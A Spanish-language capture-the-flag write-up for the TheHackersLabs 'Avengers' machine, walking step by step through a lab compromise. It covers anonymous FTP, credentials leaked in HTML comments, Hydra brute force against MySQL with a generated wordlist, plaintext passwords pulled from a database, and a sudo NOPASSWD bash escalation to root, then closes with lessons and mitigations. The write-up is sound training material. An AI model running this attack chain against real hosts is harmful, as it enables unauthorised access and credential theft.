
Writeup Avengers TheHackersLabs
## Información General

| Campo               | Detalle                                     |
| ------------------- | ------------------------------------------- |
| Plataforma          | TheHackersLabs                              |
| Máquina             | Avengers                                    |
| Dificultad          | Facil/Media                                 |
| Sistema Operativo   | Linux (Ubuntu)                              |
| IP Objetivo         | 192.168.241.194                             |
| Servicios Expuestos | FTP (21), SSH (22), HTTP (80), MySQL (3306) |
| Fecha               | 1 de octubre de 2026                        |

---

## Resumen del Ataque

La máquina **Avengers** es un reto temático de 9 flags coleccionables. El FTP permite login anónimo y filtra directamente una flag y un ZIP cifrado (`credential_mysql.txt.zip`) cuya contraseña se desconoce en ese momento. En el servidor web, varias rutas bloqueadas en `robots.txt` (`/webs/`, `/mysql/`) resultan accesibles directamente y filtran, vía comentarios HTML, una contraseña codificada en Base64 (`fuerzabruta`) que, introducida en el formulario de búsqueda de `secret.html`, revela las credenciales del usuario del sistema `hulk`.

Tras el acceso SSH como `hulk`, un recorrido por varios directorios señuelo lleva hasta un fichero cuyo propio nombre contiene la contraseña del ZIP del FTP (truco de "mira el nombre del archivo"). Dentro del ZIP descifrado aparece una contraseña de MySQL parcial (`fuerzabrutaXXXX`, XXXX en rango 0-3000), que se recupera por fuerza bruta con Hydra. Desde MySQL se extrae una tabla de usuarios del sistema con la contraseña en claro de `stif` (`escudoamerica`), quien tiene permisos **sudo NOPASSWD** sobre `bash` y `unzip`, lo que permite escalar directamente a **root**.

---

## Técnicas Usadas

- Reconocimiento de puertos con Nmap (`-p-` y `-sC -sV`)
- Login FTP anónimo y descarga de ficheros
- Enumeración de directorios web con Gobuster
- Bypass de restricciones declaradas en `robots.txt`
- Extracción de credenciales ocultas en comentarios HTML
- Decodificación Base64 (CyberChef)
- Explotación de un "easter egg" en un formulario de búsqueda
- Fuerza bruta dirigida con Hydra contra MySQL (rango numérico acotado)
- Enumeración de bases de datos MySQL remotas
- Escalada de privilegios vía `sudo` mal configurado (`NOPASSWD` sobre `bash`)

---

## Desarrollo

**1. Escaneo de puertos**

```
sudo nmap -p- -sS --open --min-rate 5000 -vvv -n -Pn -oN port 192.168.241.194
```

![](images/IMG-20261001185631592.png)

**2. Enumeración de versiones de servicio**

```
nmap -p 21,22,80,3306 -sC -sV -oN allport 192.168.241.194
```

![](images/IMG-20261001185631726.png)
![](images/IMG-20261001185631852.png)

Se confirma login FTP anónimo permitido, y en `robots.txt` ya se intuyen dos rutas de interés: `/webs/` y `/mysql/`.

**3. Acceso FTP anónimo**

```
ftp 192.168.241.194 
```

```
ftp> ls
```

![](images/IMG-20261001185631971.png)

Se descargan ambos ficheros:

```
ftp> get FLAG.txt
ftp> get credential_mysql.txt.zip
```

Flag 3/9 obtenida.

```
cat FLAG.txt                    
```

![](images/IMG-20261001185632069.png)

**4. Intento de descompresión del ZIP (vía bloqueada temporalmente)**

```
unzip credential_mysql.txt.zip 
Archive:  credential_mysql.txt.zip
[credential_mysql.txt.zip] credential_mysql.txt password: 
```

El ZIP está protegido con contraseña, que en este punto se desconoce. Se deja este fichero en espera y se continúa la enumeración por el lado web, ya que no hay más pistas disponibles aún para descifrarlo.

**5. Enumeración web inicial**

```
http://192.168.241.194/
```

![](images/IMG-20261001185632161.png)

El código fuente de `index.html` contiene un comentario al final:

![](images/IMG-20261001185632267.png)

```
<!-- Look in the /code/ directory -->
```

(Nota: esta pista hacia `/code/` queda registrada pero no llegó a explotarse en esta sesión, ya que el camino de las flags se resolvió por otras rutas; queda como posible vía adicional a revisar.)

**6. Enumeración de directorios**

```
gobuster dir -u http://192.168.241.194 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,md,txt -t 125
```

![](images/IMG-20261001185632366.png)

**7. robots.txt como mapa de rutas "ocultas"**

```
http://192.168.241.194/robots.txt
```

![](images/IMG-20261001185632473.png)

Ambas rutas, pese a estar "deshabilitadas" para buscadores, son directamente navegables.

**8. Exploración de /webs/**

```
http://192.168.241.194/webs/
```

![](images/IMG-20261001185632570.png)

**`developers.html`**: formulario de login que envía credenciales a `php/login.php`.

```
http://192.168.241.194/webs/developers.html
```

![](images/IMG-20261001185632672.png)

**`secret.html`**: contiene un formulario de búsqueda (`searchForm`) sin resultados aparentes a priori, que resultará clave más adelante.

```
http://192.168.241.194/webs/secret.html
```

![](images/IMG-20261001185632767.png)

**9. Exploración de /mysql/**

```
http://192.168.241.194/mysql/
```

![](images/IMG-20261001185632878.png)

```
http://192.168.241.194/mysql/FLAG.txt
```

Flag 2/9 obtenida.

![](images/IMG-20261001185632983.png)

```
http://192.168.241.194/mysql/database.html
```

![](images/IMG-20261001185633087.png)

El código fuente contiene un comentario con una contraseña codificada:

![](images/IMG-20261001185633182.png)

**10. Decodificación de la contraseña**

Se decodifica `V201V2JHTnVjR2haYmtveFpFZEZQUT09` con CyberChef (`https://gchq.github.io/`):

![](images/IMG-20261001185633285.png)

```
fuerzabruta
```

**11. Exploración de /flags/**

```
http://192.168.241.194/flags/
```

![](images/IMG-20261001185633388.png)

```
http://192.168.241.194/flags/FLAG.txt
```

Flag 1/9 obtenida.

![](images/IMG-20261001185633488.png)

**12. Uso de la contraseña decodificada en secret.html**

Se vuelve a `secret.html` y se introduce `fuerzabruta` en el campo de búsqueda:

```
http://192.168.241.194/webs/secret.html
```

![](images/IMG-20261001185633582.png)

![](images/IMG-20261001185633686.png)

El resultado revela un easter egg: **"¡Has encontrado a Hulk!"**, junto con unas credenciales de sistema:

```
usuario: hulk
contraseña: fuerzabruta
```

**13. Acceso SSH como hulk**

```
ssh hulk@192.168.241.194   
```

```
hulk@TheHackersLabs-Avengers:~$ whoami
```

![](images/IMG-20261001185633782.png)

```
hulk@TheHackersLabs-Avengers:~$ ls -la
```

![](images/IMG-20261001185633883.png)

`user.txt` no contiene la flag directamente, sino una pista para buscar en el directorio `db`.

```
hulk@TheHackersLabs-Avengers:~$ cat user.txt 
```

![](images/IMG-20261001185634032.png)

**14. Búsqueda de la flag 5/9 entre directorios señuelo**

```
hulk@TheHackersLabs-Avengers:~$ cd db
```

```
hulk@TheHackersLabs-Avengers:~/db$ ls
```

![](images/IMG-20261001185634133.png)

Varios de estos nombres (`f`, `g`, `no`, incluso `flag`) son señuelos; el contenido real está anidado dentro de `no_flag`:

```
hulk@TheHackersLabs-Avengers:~/db$ cd no_flag
```

```
hulk@TheHackersLabs-Avengers:~/db/no_flag$ ls 
```

![](images/IMG-20261001185634236.png)

```
hulk@TheHackersLabs-Avengers:~/db/no_flag$ cd flag
```

```
hulk@TheHackersLabs-Avengers:~/db/no_flag/flag$ ls
```

![](images/IMG-20261001185634343.png)

**Flag 5/9 obtenida.** (Los directorios `f`, `g` y `no` en el primer nivel, y `no` dentro de `no_flag`, se comprobaron como señuelos sin contenido relevante.)

```
hulk@TheHackersLabs-Avengers:~/db/no_flag/flag$ cat FLAG.txt 
```

![](images/IMG-20261001185634452.png)

**15. La pista del nombre de archivo**

```
hulk@TheHackersLabs-Avengers:~/db/no_flag/flag$ cd ../../../
hulk@TheHackersLabs-Avengers:~$ cd mysql/
```

```
hulk@TheHackersLabs-Avengers:~/mysql$ ls
hint
```

![](images/IMG-20261001185634551.png)

```
hulk@TheHackersLabs-Avengers:~/mysql$ cd hint/
hulk@TheHackersLabs-Avengers:~/mysql/hint$ ls
```

![](images/IMG-20261001185634651.png)

Los elementos `avengers`, `QUEEE` y `wo` se listaron pero no aportaron información adicional explotada en esta sesión; el contenido relevante estaba en `zip`.

```
hulk@TheHackersLabs-Avengers:~/mysql/hint$ cd zip
hulk@TheHackersLabs-Avengers:~/mysql/hint/zip$ ls
```

![](images/IMG-20261001185634758.png)

La pista indica que la contraseña del ZIP del FTP **es el propio nombre del fichero**: `shit_how_they_did_know_this_password`.

```
hulk@TheHackersLabs-Avengers:~/mysql/hint/zip$ cat shit_how_they_did_know_this_password
```

![](images/IMG-20261001185634866.png)

**16. Descompresión del ZIP del FTP**

```
unzip credential_mysql.txt.zip
```

Con la contraseña `shit_how_they_did_know_this_password`:

```
cat credential_mysql.txt        
```

![](images/IMG-20261001185634958.png)

**17. Fuerza bruta dirigida contra MySQL**

Se genera un diccionario acotado al rango indicado (0-3000):

```
seq -w 0000 3000 | sed 's/^/fuerzabruta/' > diccionario.txt
```

```
hydra -l hulk -P diccionario.txt mysql://192.168.241.194
```

![](images/IMG-20261001185635056.png)

**18. Enumeración de la base de datos MySQL**

```
mysql -h 192.168.241.194 -u hulk -p --skip-ssl
```

```
MySQL [(none)]> show databases;
```

![](images/IMG-20261001185635158.png)


```
MySQL [(none)]> use no_db;
```

```
MySQL [no_db]> show tables;
```

![](images/IMG-20261001185635250.png)

```
MySQL [no_db]> select * from users;
```

![](images/IMG-20261001185635351.png)

La tabla `users` expone la contraseña en claro del usuario del sistema **`stif`**: `escudoamerica`. Las contraseñas de `hulk` y `antman` aparecen parcialmente enmascaradas en la salida, y `thanos` aparece marcado como `NOPASSWD`

**19. Movimiento lateral a stif**

```
hulk@TheHackersLabs-Avengers:~/mysql/hint/zip$ su stif
```

```
stif@TheHackersLabs-Avengers:/home/hulk/mysql/hint/zip$ whoami
```

![](images/IMG-20261001185635450.png)

**20. Escalada de privilegios a root**

```
stif@TheHackersLabs-Avengers:/home/hulk/mysql/hint/zip$ sudo -l
```

![](images/IMG-20261001185635551.png)

`stif` puede ejecutar `bash` como cualquier usuario sin contraseña, lo que da acceso directo a root:

```
stif@TheHackersLabs-Avengers:/home/hulk/mysql/hint/zip$ sudo /usr/bin/bash
```

```
root@TheHackersLabs-Avengers:/home/hulk/mysql/hint/zip# whoami
```

![](images/IMG-20261001185635672.png)

**21. Captura de flags finales**

```
root@TheHackersLabs-Avengers:/home# cd stif/
root@TheHackersLabs-Avengers:/home/stif# cat user.txt 
```

![](images/IMG-20261001185635784.png)

```
root@TheHackersLabs-Avengers:/home/stif# cd /root
root@TheHackersLabs-Avengers:~# cat root.txt 
```

![](images/IMG-20261001185635914.png)

---
## Lecciones Aprendidas

- `robots.txt` vuelve a demostrarse como un simple mapa de rutas "interesantes" para un atacante, no como control de acceso real.
- Los comentarios HTML son un vector de fuga de credenciales habitual, incluso cuando están "codificados" en Base64: la codificación no es cifrado.
- Formularios aparentemente decorativos (como un buscador sin función visible) pueden ocultar lógica funcional del lado servidor que reacciona a entradas específicas.
- Las pistas más obvias en texto (como el nombre de un propio fichero) a veces contienen literalmente la respuesta; conviene no descartar lo evidente.
- Acotar el espacio de fuerza bruta con una pista parcial (rango numérico conocido) permite ataques dirigidos muy rápidos, en contraste con diccionarios genéricos.
- Exponer una base de datos MySQL con contraseñas de usuarios del sistema en texto plano en una tabla accesible es una fuga crítica que habilita movimiento lateral directo.
- Entradas de `sudoers` con `NOPASSWD` sobre intérpretes de shell (`bash`) anulan por completo la segmentación de privilegios.
- No todas las rutas o ficheros descubiertos en la enumeración resultan relevantes (señuelos como `f`, `g`, `no`, `QUEEE`, `wo`, o el login de `developers.html`); documentarlos evita perder tiempo repitiendo su exploración, pero también deja constancia de superficie de ataque no agotada.

---
## Medidas de Mitigación

- No depender de `robots.txt` para ocultar contenido sensible; aplicar control de acceso real (autenticación, reglas de servidor) sobre esas rutas.
- No incluir credenciales ni pistas hacia ellas en comentarios HTML, ni siquiera codificadas en Base64.
- Eliminar o deshabilitar en producción cualquier lógica de "pruebas" o easter eggs en formularios que puedan filtrar credenciales de usuarios reales.
- Nunca almacenar contraseñas de usuarios del sistema en texto plano en bases de datos de aplicación.
- Forzar políticas de contraseñas robustas y no derivadas de patrones predecibles (`palabra + número en rango acotado`).
- Revisar y restringir las entradas de `sudoers`: nunca otorgar `NOPASSWD` sobre un intérprete de shell completo (`bash`) salvo necesidad operativa justificada y auditada.
- Aplicar el principio de mínimo privilegio también a nivel de servicio MySQL: usuarios de aplicación no deberían tener visibilidad sobre tablas con datos de otros usuarios del sistema.


